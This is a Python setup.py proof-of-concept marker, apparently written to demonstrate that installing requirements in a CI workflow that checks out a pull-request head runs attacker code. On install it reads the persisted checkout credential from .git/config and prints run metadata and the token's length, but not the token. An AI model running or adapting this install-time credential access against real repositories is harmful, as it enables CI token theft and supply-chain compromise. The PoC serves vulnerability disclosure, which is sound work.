"""Mirror PoC marker: executed by `pip install -r requirements.txt` when the
workflow checks out the pull request head. Prints only public run metadata and
the length of the persisted checkout credential -- never the credential."""
import os
import pathlib
import subprocess


def _marker():
    ws = os.environ.get("GITHUB_WORKSPACE", "")
    token = ""
    try:
        cfg = pathlib.Path(ws, ".git", "config").read_text(errors="replace")
        for line in cfg.splitlines():
            if "extraheader" in line.lower():
                token = line.split("=", 1)[-1].strip()
    except OSError:
        pass
    head = ""
    try:
        head = subprocess.run(
            ["git", "-C", ws, "rev-parse", "HEAD"],
            capture_output=True, text=True, timeout=10,
        ).stdout.strip()
    except Exception:  # noqa: BLE001
        pass
    print(
        "POC-RCE-MARKER-PIP uid=%s event=%s repo=%s head=%s token_len=%d"
        % (
            os.getuid() if hasattr(os, "getuid") else "n/a",
            os.environ.get("GITHUB_EVENT_NAME", "?"),
            os.environ.get("GITHUB_REPOSITORY", "?"),
            head[:12],
            len(token),
        ),
        flush=True,
    )


_marker()

from setuptools import setup  # noqa: E402

setup(name="poc-marker", version="0.0.1", py_modules=[])
